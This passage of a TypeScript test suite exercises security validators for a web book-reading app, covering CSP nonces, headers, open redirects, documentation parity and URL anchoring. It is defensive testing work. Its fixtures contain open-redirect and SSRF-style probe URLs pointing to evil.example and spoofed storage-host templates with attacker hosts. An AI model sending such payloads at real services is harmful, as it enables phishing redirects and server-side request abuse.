          expectCspNonce: true,
        },
        {
          status: 200,
          headers: {
            'x-nonce': 'leaked-nonce',
            'content-security-policy':
              "default-src 'self'; script-src 'self' 'nonce-MTIzNDU2Nzg5MDEyMzQ1Ng=='; worker-src 'self' blob:; object-src 'none'; frame-ancestors 'none'; form-action 'self'; base-uri 'self'",
          },
          body: '<!doctype html><html><body>No matching nonce script</body></html>',
        }
      );
      expect(badNonceViolations.some((v) => v.includes("'strict-dynamic'"))).toBe(true);
      expect(badNonceViolations.some((v) => v.includes('x-nonce header must not be exposed'))).toBe(true);
      expect(badNonceViolations.some((v) => v.includes('did not stamp matching nonce='))).toBe(true);

      const forbiddenApiNonceViolations: string[] = sastValidators.validateLiveHttpSecurityResponse(
        {
          path: '/api/books?unknown_param=1',
          expectedStatus: 400,
          forbidCspNonce: true,
        },
        {
          status: 400,
          headers: {
            'x-nonce': 'leaked',
            'content-security-policy': "default-src 'self'; script-src 'self' 'nonce-MTIzNDU2Nzg5MDEyMzQ1Ng=='",
          },
          body: '{"error":"bad"}',
        }
      );
      expect(forbiddenApiNonceViolations.some((v) => v.includes('must not emit per-request CSP nonces'))).toBe(true);
      expect(forbiddenApiNonceViolations.some((v) => v.includes('x-nonce header must not be exposed'))).toBe(true);

      expect(
        sastValidators.validateLiveHttpSecurityResponse(
          {
            path: '/api/books/content?url=https://evil.example/secret.txt',
            expectedStatus: 400,
            expectNoStoreCache: true,
            expectCrossOriginResourcePolicy: 'same-origin',
            forbidStackTraces: true,
          },
          {
            status: 400,
            headers: {
              'cache-control': 'no-store, max-age=0',
              'cross-origin-resource-policy': 'same-origin',
            },
            body: '{"error":"Invalid URL"}',
          }
        )
      ).toEqual([]);

      expect(
        sastValidators.validateLiveHttpSecurityResponse(
          {
            path: '/auth/callback?next=https://evil.example/phish',
            expectedRedirectOrigin: loopbackOrigin,
            forbiddenRedirectHosts: ['evil.example'],
          },
          {
            status: 307,
            headers: {
              location: `${loopbackOrigin}/?auth_error=verification_failed`,
            },
            body: '',
          }
        )
      ).toEqual([]);

      expect(
        sastValidators.validateLiveHttpSecurityResponse(
          {
            path: '/auth/callback?next=https://evil.example/phish',
            allowedRedirectOrigins: [
              loopbackOrigin,
              ['http:', '', 'localhost:41234'].join('/'),
            ],
            forbiddenRedirectHosts: ['evil.example'],
          },
          {
            status: 307,
            headers: {
              location: `${['http:', '', 'localhost:41234'].join('/')}/?auth_error=verification_failed`,
            },
            body: '',
          }
        )
      ).toEqual([]);

      const wrongPortViolations: string[] = sastValidators.validateLiveHttpSecurityResponse(
        {
          path: '/auth/callback?next=https://evil.example/phish',
          allowedRedirectOrigins: [
            loopbackOrigin,
            ['http:', '', 'localhost:41234'].join('/'),
          ],
          forbiddenRedirectHosts: ['evil.example'],
        },
        {
          status: 307,
          headers: {
            location: `${['http:', '', 'localhost:3000'].join('/')}/?auth_error=verification_failed`,
          },
          body: '',
        }
      );
      expect(wrongPortViolations.some((v) => v.includes('open redirect escaped'))).toBe(true);

      const headerViolations: string[] = sastValidators.validateLiveHttpSecurityResponse(
        {
          path: '/',
          expectedStatus: 200,
          expectSecurityHeaders: true,
          forbidStackTraces: true,
        },
        {
          status: 500,
          headers: {
            'x-frame-options': 'SAMEORIGIN',
            'content-security-policy': "default-src 'self'; script-src 'unsafe-eval'",
          },
          body: 'Error: boom\n    at Object.<anonymous> (/app/page.tsx:10:2)',
        }
      );
      expect(headerViolations.some((v) => v.includes('expected HTTP 200, received 500'))).toBe(true);
      expect(headerViolations.some((v) => v.includes('X-Frame-Options must be "DENY"'))).toBe(true);
      expect(headerViolations.some((v) => v.includes("must not contain 'unsafe-eval'"))).toBe(true);
      expect(headerViolations.some((v) => v.includes('leaked internal stack trace'))).toBe(true);

      const openRedirectViolations: string[] = sastValidators.validateLiveHttpSecurityResponse(
        {
          path: '/auth/callback?next=https://evil.example/phish',
          expectedRedirectOrigin: loopbackOrigin,
          forbiddenRedirectHosts: ['evil.example'],
        },
        {
          status: 307,
          headers: {
            location: 'https://evil.example/phish',
          },
          body: '',
        }
      );
      expect(openRedirectViolations.some((v) => v.includes('open redirect escaped'))).toBe(true);
      expect(openRedirectViolations.some((v) => v.includes('leaked forbidden external host "evil.example"'))).toBe(true);
    });
  });

  describe('auditSecurityDocumentationParity', () => {
    it('passes when SECURITY.md compiled markers cover all live ESLint rules, SAST exports, DB table count, and feed integrity tokens', () => {
      const securityPlugin = require('../eslint-rules/bookarium-security.js');
      const liveRules = Object.keys(securityPlugin.rules);
      const liveExports = Object.keys(sastValidators);
      const compiledDoc = [
        '# Security Policy',
        '<!-- BEGIN:security-architecture -->',
        `PostgreSQL RLS enforced across all 14 database tables.`,
        `Active ESLint rules: ${liveRules.join(', ')}.`,
        `Stateless SAST validators: ${liveExports.join(', ')}.`,
        'Feed safety: scripts/sync-gutenberg-catalog.js verifies expectedBytes and companion .sha256 sidecars.',
        '<!-- END:security-architecture -->',
      ].join('\n');

      expect(
        sastValidators.auditSecurityDocumentationParity({
          securityMarkdown: compiledDoc,
          eslintRuleNames: liveRules,
          sastValidatorExports: liveExports,
          expectedDbTableCount: 14,
          syncCatalogText: 'const h = crypto.createHash("sha256"); const size = expectedBytes;',
        })
      ).toEqual([]);
    });

    it('flags missing markers, newly added undocumented ESLint rules or SAST exports, table-count drift, and missing feed integrity tokens', () => {
      const violations: string[] = sastValidators.auditSecurityDocumentationParity({
        securityMarkdown: [
          '# Security Policy',
          '<!-- BEGIN:security-architecture -->',
          'PostgreSQL RLS enforced across all 12 database tables.',
          '<!-- END:security-architecture -->',
        ].join('\n'),
        eslintRuleNames: ['no-unsafe-fetch', 'no-undocumented-10th-rule'],
        sastValidatorExports: ['validateEnvAndPrivilegeBoundariesAst', 'validateNewExperimentalGuard'],
        expectedDbTableCount: 14,
        syncCatalogText: 'crypto.createHash("sha256"); --list-only expectedBytes;',
      });

      expect(violations.some((v) => v.includes('no-undocumented-10th-rule'))).toBe(true);
      expect(violations.some((v) => v.includes('validateNewExperimentalGuard'))).toBe(true);
      expect(violations.some((v) => v.includes('expected RLS table count matching 14'))).toBe(true);
      expect(violations.some((v) => v.includes('sync-gutenberg-catalog.js'))).toBe(true);
      expect(violations.some((v) => v.includes('.sha256'))).toBe(true);
      expect(violations.some((v) => v.includes('expectedBytes'))).toBe(true);

      const strippedMarkers: string[] = sastValidators.auditSecurityDocumentationParity({
        securityMarkdown: '# Security Policy\nNo markers here.',
        eslintRuleNames: [],
        sastValidatorExports: [],
        expectedDbTableCount: 0,
      });
      expect(strippedMarkers.some((v) => v.includes('<!-- BEGIN:security-architecture -->'))).toBe(true);
    });
  });

  describe('auditLegalDocumentationParity', () => {
    it('passes against live privacy/page.tsx, copyright/page.tsx, and AccountDeleteModal.tsx specs', () => {
      const privacySource = fs.readFileSync(
        path.join(ROOT_DIR, 'src/app/privacy/page.tsx'),
        'utf-8'
      );
      const copyrightSource = fs.readFileSync(
        path.join(ROOT_DIR, 'src/app/copyright/page.tsx'),
        'utf-8'
      );
      const deleteModalSource = fs.readFileSync(
        path.join(ROOT_DIR, 'src/components/account/AccountDeleteModal.tsx'),
        'utf-8'
      );
      const astParser = require('./ast-parser.js');
      const swMeta = astParser.extractServiceWorkerMetadata(ROOT_DIR);
      const runtimeSpec = astParser.extractRuntimeSpecConstants(ROOT_DIR);

      expect(
        sastValidators.auditLegalDocumentationParity({
          privacySource,
          copyrightSource,
          deleteModalSource,
          swCacheName: swMeta.cacheName,
          maxCachedCovers: runtimeSpec.caches.maxCachedCovers,
          coverCacheTtlDays: runtimeSpec.caches.coverCacheTtlDays,
          defaultOfflineStorageLimitMb: runtimeSpec.stores.defaultOfflineStorageLimitMb,
          cdnTextSeconds: runtimeSpec.routeCache.contentText.sMaxAge,
          cdnCoverSeconds: runtimeSpec.routeCache.contentCover.sMaxAge,
        })
      ).toEqual([]);
    });

    it('detects SW/cache/cookie/CDN TTL drift, bare 300 duration false-positives, missing offlineStorageLimitMb, and missing AccountDeleteModal warnings', () => {
      const violations: string[] = sastValidators.auditLegalDocumentationParity({
        privacySource:
          '7. Infrastructure Partners Vercel Web Analytics duration-300 cover_cache 30-day Clear All Local Data',
        copyrightSource:
          'Works remain protected until at least 2026. Standard Ebooks 6. Open Cultural Preservation Partners cover_cache duration-300 gutenberg.readingroo.ms aleph.pglaf.org gutenberg.pglaf.org fallback HTTP mirrors',
        deleteModalSource: 'We sent a confirmation link.',
        swCacheName: 'bookarium-app-shell-v99',
        maxCachedCovers: 300,
        coverCacheTtlDays: 30,
        defaultOfflineStorageLimitMb: 100,
        cdnTextSeconds: 86400,
        cdnCoverSeconds: 2592000,
      });

      expect(violations.some((v) => v.includes('bookarium-app-shell-v99'))).toBe(true);
      expect(violations.some((v) => v.includes('300 covers') && v.includes('privacy/page.tsx'))).toBe(true);
      expect(violations.some((v) => v.includes('300 covers') && v.includes('copyright/page.tsx'))).toBe(true);
      expect(violations.some((v) => v.includes('100 MiB'))).toBe(true);
      expect(violations.some((v) => v.includes('bookarium-geo-country'))).toBe(true);
      expect(violations.some((v) => v.includes('86400'))).toBe(true);
      expect(violations.some((v) => v.includes('2592000'))).toBe(true);
      expect(violations.some((v) => v.includes('until at least 2026'))).toBe(true);
      expect(violations.some((v) => v.includes('Standard Ebooks'))).toBe(true);
      expect(violations.some((v) => v.includes('Open Cultural Preservation Partners'))).toBe(true);
      expect(violations.some((v) => v.includes('Infrastructure Partners'))).toBe(true);
      expect(violations.some((v) => /gutenberg\.readingroo\.ms/.test(v))).toBe(true);
      expect(violations.some((v) => /aleph\.pglaf\.org/.test(v))).toBe(true);
      expect(violations.some((v) => /gutenberg\.pglaf\.org/.test(v))).toBe(true);
      expect(violations.some((v) => v.includes('fallback HTTP mirrors'))).toBe(true);
      expect(
        violations.some((v) => v.includes('Project Gutenberg Literary Archive Foundation'))
      ).toBe(true);
      expect(violations.some((v) => v.includes('not officially affiliated'))).toBe(true);
      expect(violations.some((v) => v.includes('same browser'))).toBe(true);
      expect(violations.some((v) => v.includes('offline downloads'))).toBe(true);
    });

    it('strips JSX, single-line, and block/JSDoc comments before scanning legal disclosures', () => {
      const commentedOnly = `
        // bookarium-app-shell-v99 300 covers 30-day cover_cache 100 MiB bookarium-geo-country
        /* public, max-age=0, s-maxage=86400 public, max-age=86400, s-maxage=2592000 1836 1846 */
        {/* Clear All Local Data offline downloads Same-browser archive cache rsync ftp.ibiblio.org */}
        export default function Page() { return <main>Empty shell</main>; }
      `;
      const violations: string[] = sastValidators.auditLegalDocumentationParity({
        privacySource: commentedOnly,
        copyrightSource: commentedOnly,
        deleteModalSource: commentedOnly,
        swCacheName: 'bookarium-app-shell-v99',
        maxCachedCovers: 300,
        coverCacheTtlDays: 30,
        defaultOfflineStorageLimitMb: 100,
        cdnTextSeconds: 86400,
        cdnCoverSeconds: 2592000,
      });

      expect(violations.some((v) => v.includes('bookarium-app-shell-v99'))).toBe(true);
      expect(violations.some((v) => v.includes('300 covers') && v.includes('privacy/page.tsx'))).toBe(true);
      expect(violations.some((v) => v.includes('300 covers') && v.includes('copyright/page.tsx'))).toBe(true);
      expect(violations.some((v) => v.includes('bookarium-geo-country'))).toBe(true);
      expect(violations.some((v) => v.includes('offline downloads'))).toBe(true);
    });
  });

  describe('validateProxyAndAuthHardeningAst', () => {
    it('passes against live proxy, country-resolver, api-utils, auth callback, and supabase client modules', () => {
      expect(
        sastValidators.validateProxyAndAuthHardeningAst({
          proxyCode: fs.readFileSync(path.join(ROOT_DIR, 'src/proxy.ts'), 'utf-8'),
          countryResolverCode: fs.readFileSync(path.join(ROOT_DIR, 'src/lib/country-resolver.ts'), 'utf-8'),
          apiUtilsCode: fs.readFileSync(path.join(ROOT_DIR, 'src/lib/api-utils.ts'), 'utf-8'),
          authCallbackCode: fs.readFileSync(path.join(ROOT_DIR, 'src/app/auth/callback/route.ts'), 'utf-8'),
          supabaseClientCode: fs.readFileSync(path.join(ROOT_DIR, 'src/lib/supabase/client.ts'), 'utf-8'),
          supabaseServerCode: fs.readFileSync(path.join(ROOT_DIR, 'src/lib/supabase/server.ts'), 'utf-8'),
          supabaseMiddlewareCode: fs.readFileSync(path.join(ROOT_DIR, 'src/lib/supabase/middleware.ts'), 'utf-8'),
        })
      ).toEqual([]);
    });

    it('flags missing CSP header scrub, un-gated cf-ipcountry, missing callback no-store, or missing secure cookie binding', () => {
      const violations: string[] = sastValidators.validateProxyAndAuthHardeningAst({
        proxyCode: 'export const config = { matcher: ["/(.*)"] };',
        countryResolverCode: 'export const f = (h: Headers) => h.get("cf-ipcountry");',
        apiUtilsCode: 'export const g = (h: Headers) => h.get("x-vercel-forwarded-for");',
        authCallbackCode: 'export async function GET() { return NextResponse.redirect("/a"); }',
        supabaseClientCode: 'export const c = () => null;',
        supabaseServerCode: 'export const s = () => null;',
        supabaseMiddlewareCode: 'export const m = () => null;',
      });
      expect(violations.some((v) => v.includes('content-security-policy'))).toBe(true);
      expect(violations.some((v) => v.includes('cf-ipcountry'))).toBe(true);
      expect(violations.some((v) => v.includes('x-vercel-forwarded-for'))).toBe(true);
      expect(violations.some((v) => v.includes('Cache-Control: no-store'))).toBe(true);
      expect(violations.some((v) => v.includes('secure'))).toBe(true);
    });
  });

  describe('validateCspBuilderAst', () => {
    it('passes live src/lib/csp.ts and rejects missing nonce bypasses, unsafe-inline scripts, ungated eval, or raw JSON-LD', () => {
      const liveCsp = fs.readFileSync(path.join(ROOT_DIR, 'src/lib/csp.ts'), 'utf-8');
      expect(sastValidators.validateCspBuilderAst(liveCsp)).toEqual([]);

      const badCsp = `
        export function generateCspNonce() { return 'static'; }
        export function shouldAttachDocumentCspNonce(pathname: string) { return !pathname.startsWith('/api/'); }
        export function buildContentSecurityPolicy() {
          return "script-src 'self' 'unsafe-inline' 'unsafe-eval'";
        }
        export function serializeJsonLd(data: unknown) { return JSON.stringify(data); }
      `;
      const cspViolations: string[] = sastValidators.validateCspBuilderAst(badCsp);
      expect(cspViolations.some((v) => v.includes('getRandomValues'))).toBe(true);
      expect(cspViolations.some((v) => v.includes('/covers/'))).toBe(true);
      expect(cspViolations.some((v) => v.includes('/og/'))).toBe(true);
      expect(cspViolations.some((v) => v.includes("worker-src 'self' blob:"))).toBe(true);
      expect(cspViolations.some((v) => v.includes("'unsafe-inline'"))).toBe(true);
      expect(cspViolations.some((v) => v.includes("'unsafe-eval'"))).toBe(true);
      expect(cspViolations.some((v) => v.includes('serializeJsonLd'))).toBe(true);
    });
  });

  describe('validateR2ClientSecurityAst', () => {
    it('passes live src/lib/r2-client.ts and rejects missing redirect:manual, PG host fallbacks, or missing caps', () => {
      const liveR2 = fs.readFileSync(path.join(ROOT_DIR, 'src/lib/r2-client.ts'), 'utf-8');
      expect(sastValidators.validateR2ClientSecurityAst(liveR2)).toEqual([]);

      const badR2 = `
        export async function fetchR2BookText(id: number) {
          await fetch(\`https://\${id}.r2.cloudflarestorage.com/key\`);
          return fetch('https://www.gutenberg.org/files/1/1-0.txt');
        }
      `;
      const r2Violations: string[] = sastValidators.validateR2ClientSecurityAst(badR2);
      expect(r2Violations.some((v) => v.includes('bucket traversal'))).toBe(true);
      expect(r2Violations.some((v) => v.includes('MAX_R2_BOOK_BYTES'))).toBe(true);
      expect(r2Violations.some((v) => v.includes('redirect: "manual"'))).toBe(true);
      expect(r2Violations.some((v) => v.includes('Project Gutenberg'))).toBe(true);

      const spoofedR2Templates = [
        'const bad = `https://evil.com/.r2.cloudflarestorage.com/${id}`;',
        'const bad = `https://${id}.r2.cloudflarestorage.com.evil.com/${id}`;',
        'const bad = `http://${id}.r2.cloudflarestorage.com/${id}`;',
        'const bad = `https://attacker@${id}.r2.cloudflarestorage.com/${id}`;',
      ];
      for (const spoofSnippet of spoofedR2Templates) {
        const spoofedSource = `
          const MAX_R2_BOOK_BYTES = 15 * 1024 * 1024;
          const MAX_R2_COVER_BYTES = 2 * 1024 * 1024;
          export async function run(id: string) {
            if (id.includes('..')) return null;
            ${spoofSnippet}
            return fetch(bad, { redirect: 'manual' });
          }
        `;
        const spoofViolations: string[] = sastValidators.validateR2ClientSecurityAst(spoofedSource);
        expect(spoofViolations.some((v) => v.includes('anchor upstream URLs'))).toBe(true);
      }
    });
  });
});
